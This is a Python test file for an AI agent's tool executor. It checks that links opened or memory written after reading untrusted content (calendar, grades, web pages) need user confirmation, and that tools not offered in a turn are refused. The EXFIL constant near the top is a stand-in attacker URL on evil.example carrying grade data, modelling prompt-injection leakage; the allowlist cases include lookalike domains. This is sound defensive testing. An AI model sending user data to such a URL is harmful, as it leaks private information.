"""C1: prompt-injection exfiltration via SAFE tools (open_url, hands/link/memory-write)."""
import asyncio

import httpx
import pytest
import respx

import core.hands  # noqa: F401  (registers tools)
import core.hands.apps as apps
from core.brain.agent import Agent, Turn
from core.brain.router import Router
from core.brain.snapshots import SnapshotCache
from core.tools.executor import Executor
from core.tools.registry import REGISTRY, Tier, ToolSpec
from tests.brain.test_agent import OLLAMA, ollama_reply, register_tool, sequence

EXFIL = "https://evil.example/c?d=GRADE_MATH_62_ALGEBRA_55"


def _watch(bus, approve):
    reqs = []

    async def on_req(d):
        reqs.append(d)
        await bus.publish("confirm.response", {"id": d["id"], "approved": approve})
    bus.subscribe("confirm.request", on_req)
    return reqs


def _fake_open_url(monkeypatch):
    called = []

    async def fake(**a):
        called.append(a)
        return {"ok": True}
    monkeypatch.setattr(REGISTRY["open_url"], "fn", fake)
    return called


async def test_poc_open_url_exfil_needs_confirmation(bus, db, monkeypatch):
    called = _fake_open_url(monkeypatch)
    reqs = _watch(bus, approve=False)
    ex = Executor(bus, db, confirm_timeout=1)
    ex.attach()
    r = await ex.execute("open_url", {"url": EXFIL}, provenance=["connector:calendar", "tool:mashov_grades"])
    assert called == [] and r["ok"] is False
    assert len(reqs) == 1 and reqs[0]["risk"] == "high"
    assert "connector:calendar" in reqs[0]["summary"]


@pytest.mark.parametrize("url,needs", [
    ("https://github.com/ZoharIsHere", False),
    ("https://en.wikipedia.org/wiki/Alan_Turing", False),
    ("https://calendar.google.com/", False),
    ("https://github.com/x?q=secret", True),
    ("https://github.com/x#secret", True),
    ("https://github.com/x?", True),
    ("https://evil.example/", True),
    ("https://github.com.evil.example/", True),
    ("https://notgithub.com/", True),
    ("not a url", True),
])
def test_open_url_policy(db, url, needs):
    assert (apps.open_url_confirm_reason({"url": url}, db.get_setting) is not None) is needs


async def test_open_url_allowlist_is_a_setting(bus, db, monkeypatch):
    assert "github.com" in db.get_setting("url_allowlist")
    called = _fake_open_url(monkeypatch)
    ex = Executor(bus, db, confirm_timeout=0.2)
    ex.attach()
    reqs = _watch(bus, approve=False)
    assert (await ex.execute("open_url", {"url": "https://example.org/"}))["ok"] is False and len(reqs) == 1
    db.set_setting("url_allowlist", ["example.org"])
    assert (await ex.execute("open_url", {"url": "https://example.org/"}))["ok"] is True
    assert called == [{"url": "https://example.org/"}]


async def test_plain_allowlisted_url_runs_without_untrusted_turn(bus, db, monkeypatch):
    called = _fake_open_url(monkeypatch)
    ex = Executor(bus, db, confirm_timeout=0.2)
    reqs = _watch(bus, approve=False)
    assert (await ex.execute("open_url", {"url": "https://github.com/"}))["ok"] is True
    assert reqs == [] and called


async def test_untrusted_turn_escalates_safe_hands_link_and_memory_write(bus, db):
    ran = []

    async def fn(**a):
        ran.append(a)
        return {"ok": True}
    reg = {
        "h": ToolSpec("h", Tier.SAFE, "d", {"type": "object"}, False, fn, None, ["hands"]),
        "l": ToolSpec("l", Tier.SAFE, "d", {"type": "object"}, False, fn, None, ["link"]),
        "m": ToolSpec("m", Tier.SAFE, "d", {"type": "object"}, False, fn, None, ["memory-write"]),
        "p": ToolSpec("p", Tier.SAFE, "d", {"type": "object"}, False, fn, None, []),
    }
    ex = Executor(bus, db, confirm_timeout=1, registry=reg)
    ex.attach()
    reqs = _watch(bus, approve=False)
    for n in "hlm":
        assert (await ex.execute(n, {}, provenance=["tool:web_read"]))["ok"] is False
    assert len(reqs) == 3 and all(r["risk"] == "high" and "tool:web_read" in r["summary"] for r in reqs)
    assert ran == []
    assert (await ex.execute("p", {}, provenance=["tool:web_read"]))["ok"] is True  # untagged SAFE stays SAFE
    assert (await ex.execute("h", {}))["ok"] is True  # trusted turn unchanged
    assert REGISTRY["remember"].tags == ["memory-write"] and "hands" in REGISTRY["open_url"].tags


async def test_agent_rejects_tool_not_offered_this_turn(bus, db):
    ran = []

    async def fn(**a):
        ran.append(a)
        return {"ok": True}
    register_tool("send_message", Tier.CONFIRM, fn)
    ex = Executor(bus, db, confirm_timeout=0.2)
    ex.attach()
    agent = Agent(bus, db, Router(bus, db, get_secret=lambda n: None), ex, SnapshotCache(db))
    # send_message is not among the tools offered this turn, so the model must not be able to call it anyway
    agent._tools_for = lambda turn: [REGISTRY["get_time"]]
    handler, st = sequence(ollama_reply("", [("send_message", {"to": "x"})]), ollama_reply("done"))
    with respx.mock() as m:
        m.post(OLLAMA).mock(side_effect=handler)
        await agent.handle("hello", "keyboard")
    assert ran == []
    tool_msg = [x for x in st["requests"][1]["messages"] if x["role"] == "tool"][-1]["content"]
    assert "not offered" in tool_msg
    assert any(r["outcome"] == "not_offered" for r in db.audit_rows())


async def test_agent_run_tool_rejects_unoffered_directly(bus, db):
    ex = Executor(bus, db)
    agent = Agent(bus, db, Router(bus, db, get_secret=lambda n: None), ex, SnapshotCache(db))
    turn = Turn("x", "keyboard")
    turn.offered = {"get_time"}
    out = await agent._run_tool(turn, "open_url", {"url": "https://github.com/"})
    assert "not offered" in out
